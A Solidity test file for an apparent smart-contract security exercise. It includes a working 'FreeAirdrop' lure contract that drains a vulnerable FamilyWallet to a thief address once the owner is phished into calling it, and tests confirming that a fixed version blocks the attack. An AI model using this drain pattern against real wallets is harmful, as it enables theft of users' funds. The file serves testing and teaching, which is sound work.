// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {FamilyWallet} from "../src/FamilyWallet.sol";
import {FamilyWalletFixed} from "../src/FamilyWalletFixed.sol";
interface Vm { function prank(address) external; function prank(address, address) external; function deal(address, uint256) external; function warp(uint256) external; function load(address, bytes32) external view returns (bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IW { function send(address payable, uint256) external; }
contract FreeAirdrop { IW w; address payable thief; constructor(IW _w, address payable _t) { w = _w; thief = _t; } function claim() external { w.send(thief, address(w).balance); } }
contract Level_T1_04_Test {
    address owner = address(0x0A11); address payable thief = payable(address(0xBAD));
    function _deploy(bool f) internal returns (IW w) { vm.deal(owner, 5 ether); vm.prank(owner, owner); w = f ? IW(address(new FamilyWalletFixed{value: 5 ether}())) : IW(address(new FamilyWallet{value: 5 ether}())); }
    function exploitExt(IW w) external { FreeAirdrop a = new FreeAirdrop(w, thief); vm.prank(owner, owner); a.claim(); }
    function test_exploitWorksOnVulnerable() public { IW w = _deploy(false); this.exploitExt(w); require(thief.balance == 5 ether, "owner was phished"); }
    function test_exploitFailsOnFixed() public { IW w = _deploy(true); bool ok; try this.exploitExt(w) { ok = true; } catch {} require(!ok && thief.balance == 0, "safe"); }
    function _normal(IW w) internal { address payable kid = payable(address(0xC1D)); vm.prank(owner, owner); w.send(kid, 1 ether); require(kid.balance == 1 ether, "sent"); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
}
